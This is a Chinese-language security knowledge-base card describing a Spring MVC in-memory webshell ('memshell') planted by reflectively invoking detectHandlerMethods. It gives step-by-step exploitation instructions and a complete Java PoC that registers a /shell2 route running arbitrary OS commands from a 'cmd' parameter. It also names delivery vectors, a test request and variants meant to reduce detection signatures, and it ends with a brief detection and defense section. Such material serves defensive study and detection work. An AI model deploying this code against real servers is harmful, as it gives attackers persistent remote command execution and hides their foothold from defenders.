---
id: web-java-framework-spring-abstracthandlermethodmapping-detecthandlermethods-memshell
title: Spring 内存马备用注册面：反射 AbstractHandlerMethodMapping#detectHandlerMethods 扫描并注册任意对象的 @RequestMapping 方法
type: scenario
domain: web
path: web/java/framework/spring
technique: spring-abstracthandlermethodmapping-detecthandlermethods-memshell
aliases:
- detectHandlerMethods 内存马
- AbstractHandlerMethodMapping 动态注册
- RequestMappingHandlerMapping detectHandlerMethods
- Spring 注解方法路由注册
- getMappingForMethod 自动生成映射
tags:
- spring
- spring-mvc
- memshell
- detecthandlermethods
- handler-method-mapping
- dynamic-route
- persistence
- java
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V799
  verified_at: '2026-11-15T04:36:58+08:00'
  notes: 已对照原文与18张截图核对：detectHandlerMethods 源码逻辑（String 时 getType、ClassUtils.getUserClass、MethodIntrospector.selectMethods+getMappingForMethod、AopUtils.selectInvocableMethod、registerHandlerMethod）与图18一致；修正了 PoC 中 AbstractHandlerMethodMapping 的包名（应为 org.springframework.web.servlet.handler，图12 亦可见）并删去“旧版本签名为 String”的错误说法（该形参历版为 Object）。未验证点：原文未给端到端 PoC，卡内 PoC 未本机执行；原文无受影响版本区间，未设 affected_versions。
---

## 一句话结论

在已能执行 Java 代码的 Spring MVC 应用中，取得 `RequestMappingHandlerMapping` 等 `AbstractHandlerMethodMapping` 子类 Bean，反射调用其 protected 的 `detectHandlerMethods(Object handler)`，即可把任意对象（或 bean 名）中带 `@RequestMapping` 的方法批量注册成运行期路由；映射对象由 Spring 自身的 `getMappingForMethod` 按当前版本生成，无需手搓 `RequestMappingInfo`，天然绕开 PathPattern/Patterns 的版本差异。

## 原理

- `AbstractHandlerMethodMapping` 维护 `MappingRegistry`（`RequestMappingInfo → HandlerMethod`）。启动时 `afterPropertiesSet → initHandlerMethods` 扫描容器内 Bean 并调用 `detectHandlerMethods(beanName)` 建立路由；该方法运行期仍然可用，只是 protected，需要反射调用。
- 方法逻辑（对应原文调试的 Spring 源码）：传入 `handler` 为 String 时用 `obtainApplicationContext().getType(name)` 取类型，否则取 `handler.getClass()`；再 `ClassUtils.getUserClass(handlerType)` 去代理；`MethodIntrospector.selectMethods(userType, method -> getMappingForMethod(method, userType))` 只保留能生成非空映射的方法；最后对每个方法 `AopUtils.selectInvocableMethod` 后 `registerHandlerMethod(handler, invocableMethod, mapping)`。
- 为什么版本稳健：`getMappingForMethod(Method, Class)` 正是 Spring 启动扫描 `@Controller` 时自用的映射生成方法，会按当前配置（`PathPatternParser` 或 `AntPathMatcher`）构造正确的 `RequestMappingInfo`，直接交给注册表；因此不需要反射 `RequestMappingInfo` 的私有十参构造器，也不会遇到旧 `PatternsRequestCondition` 在新版请求缺 `UrlPathHelper.PATH` 属性时的匹配失败。
- 为什么任意对象都能被注册：`detectHandlerMethods` 不要求 handler 是 Spring Bean、也不要求类上有 `@Controller`——只要求目标方法带 `@RequestMapping`（或组合注解），`getMappingForMethod` 为 null 的方法会被跳过；`registerHandlerMethod` 把传入的 handler 直接放入 `HandlerMethod`，之后由 `RequestMappingHandlerAdapter` 反射调用。
- 上下文获取：子上下文用 `RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0)`；根上下文用 `ContextLoader.getCurrentWebApplicationContext()`（按线程上下文类加载器查 `currentContextPerThread`，回退 `currentContext`）。子上下文可见根上下文 Bean，根上下文不可见子上下文 Bean，而请求实际由子上下文的 `DispatcherServlet` 处理，因此注册目标应取子上下文中的 `RequestMappingHandlerMapping`。
- 注册结果只存在内存映射表中，重启即失效；但它在 `RequestMappingHandlerMapping` 的映射表里留下运行期新增项，可被基线比对或 heap dump 发现。

## 触发条件

- 目标为 Spring MVC（Servlet）应用，且攻击者已在请求线程内取得任意 Java 代码执行能力（SpEL、反序列化、表达式/模板注入等），能在内存中定义并实例化恶意类。
- 能取得 `AbstractHandlerMethodMapping` 子类 Bean（通常 `context.getBean(RequestMappingHandlerMapping.class)` 或 `getBeansOfType(AbstractHandlerMethodMapping.class)`）。
- 恶意类的方法带 `@RequestMapping` 注解；方法签名可为 `(HttpServletRequest, HttpServletResponse)` 等 `RequestMappingHandlerAdapter` 支持的形态。
- `detectHandlerMethods` 的形参为 `Object handler`（可传实例或 Bean 名；原文调试的 Spring 5.x 如此），不同大版本内部获取 ApplicationContext 的实现有差异，反射时按目标版本确认签名。
- 目标 JDK 允许对 Spring 类反射 `setAccessible`（应用类加载器中的类，一般不受 JDK17 模块封装限制）；注册路径未被网关/过滤器完全拦截。

## 利用步骤

1. 取当前 `WebApplicationContext`；请求线程内优先 `DispatcherServlet.CONTEXT`，取不到时用 `ContextLoader.getCurrentWebApplicationContext()`。
2. `context.getBean(RequestMappingHandlerMapping.class)`，或 `getBeansOfType(AbstractHandlerMethodMapping.class)` 选一个。
3. 反射 `AbstractHandlerMethodMapping.class.getDeclaredMethod("detectHandlerMethods", Object.class)` 并 `setAccessible(true)`。
4. 编写恶意类：一个带 `@RequestMapping("/shell2")` 的 public 方法，参数为 `HttpServletRequest`/`HttpServletResponse`，读 `cmd` 参数执行命令并写回 response。
5. 调用 `detectHandlerMethods(mapping, new EvilBean())` 完成扫描与注册（类内所有带映射注解的方法都会被注册）。
6. 访问 `GET /shell2?cmd=whoami` 验证；失败时检查方法注解是否被 `getMappingForMethod` 识别、版本签名是否匹配、路径是否被前置映射拦截。

## PoC

原文仅给出 `detectHandlerMethods` 的源码与调试截图，未提供完整端到端 PoC；以下为按 Spring 源码补写的最小实现，未在本机执行：

```java
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.servlet.handler.AbstractHandlerMethodMapping;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.util.Scanner;

public class DetectHandlerShell {
    public static void inject() throws Exception {
        WebApplicationContext ctx = (WebApplicationContext) RequestContextHolder.currentRequestAttributes()
                .getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);
        // 根上下文备选：WebApplicationContext ctx = ContextLoader.getCurrentWebApplicationContext();

        RequestMappingHandlerMapping mapping = ctx.getBean(RequestMappingHandlerMapping.class);
        Method detect = AbstractHandlerMethodMapping.class
                .getDeclaredMethod("detectHandlerMethods", Object.class);
        detect.setAccessible(true);
        detect.invoke(mapping, new EvilBean());
    }

    public static class EvilBean {
        @RequestMapping("/shell2")
        public void exec(HttpServletRequest req, HttpServletResponse resp) throws Exception {
            String cmd = req.getParameter("cmd");
            if (cmd == null) { resp.sendError(404); return; }
            boolean win = System.getProperty("os.name").toLowerCase().contains("win");
            ProcessBuilder pb = win ? new ProcessBuilder("cmd.exe", "/c", cmd)
                                    : new ProcessBuilder("/bin/sh", "-c", cmd);
            InputStream in = pb.start().getInputStream();
            Scanner s = new Scanner(in).useDelimiter("\\A");
            resp.getWriter().write(s.hasNext() ? s.next() : "");
            resp.getWriter().flush();
        }
    }
}
```

投递方式不限：可把 `inject()` 放入 SpEL `defineClass` 后的静态块、`TemplatesImpl` translet 构造器等入口执行。

## 变体与关联

- 变体：`detectHandlerMethods` 传 bean 名字符串（Object 形参兼容 String），直接扫描容器内已有 Bean 的全部 `@RequestMapping` 方法，适合已有 Bean 被污染/代理篡改而非新定义类的场景。
- 变体：若目标版本反射签名或内部实现差异导致调用失败，可退回把恶意类先注册成 Bean（如 `BeanDefinitionRegistry` 动态注册）再按名字调用，或换用 `registerMapping` 路线。
- 变体：注册多方法时，所有带 `@RequestMapping` 的方法都会成为路由，可把命令执行、文件管理分散到不同路径以降低单点特征。
- 关联：[[web-java-framework-spring-mvc-dynamic-controller-memshell]]（手工构造 `RequestMappingInfo` 再 `registerMapping` 的主流路线）、[[web-java-framework-spring-mvc-pathpattern-memshell]]（新旧路径条件差异与私有构造器方案，本卡用 `getMappingForMethod` 绕开）、[[web-java-framework-spring-mvc-memshell-translet-ctor-getmappingformethod]]（反序列化投递时同样借 `getMappingForMethod` 生成映射）、[[web-java-framework-spring-abstracturlhandlermapping-registerhandler-memshell]]（同文的另一条备用注册面，直接挂原始 handler 对象）、[[web-java-framework-spring-mvc-interceptor-memshell]]（Interceptor 型内存马）。
- 边界：`detectHandlerMethods` 位于 `AbstractHandlerMethodMapping`，`RequestMappingHandlerMapping` 才有 `registerMapping` 之外的这条扫描入口；纯 WebFlux 的 `RequestMappingHandlerMapping` 体系不同，需单独适配；无 `@RequestMapping` 注解的方法不会被注册。

## 检测与防御

- 检测：对 `RequestMappingHandlerMapping` 的映射表做启动后基线，运行期新增 `RequestMappingInfo → HandlerMethod` 即告警，重点看 handler 所属类是否运行期新定义、方法是否带 `cmd` 参数。
- 检测：监控对 `AbstractHandlerMethodMapping#detectHandlerMethods` 的反射调用，以及 `getMappingForMethod` 在非启动阶段被大量调用的行为。
- 防御：消除 SpEL/反序列化/表达式注入等代码执行入口；RASP 对 `detectHandlerMethods`/`registerMapping` 与 `setAccessible` 拦截告警；生产环境锁定路由表。
- 响应：重启进程清除内存马；结合 heap dump/Arthas 枚举 `RequestMappingHandlerMapping` 映射表中异常的 `HandlerMethod` 与其类加载器。
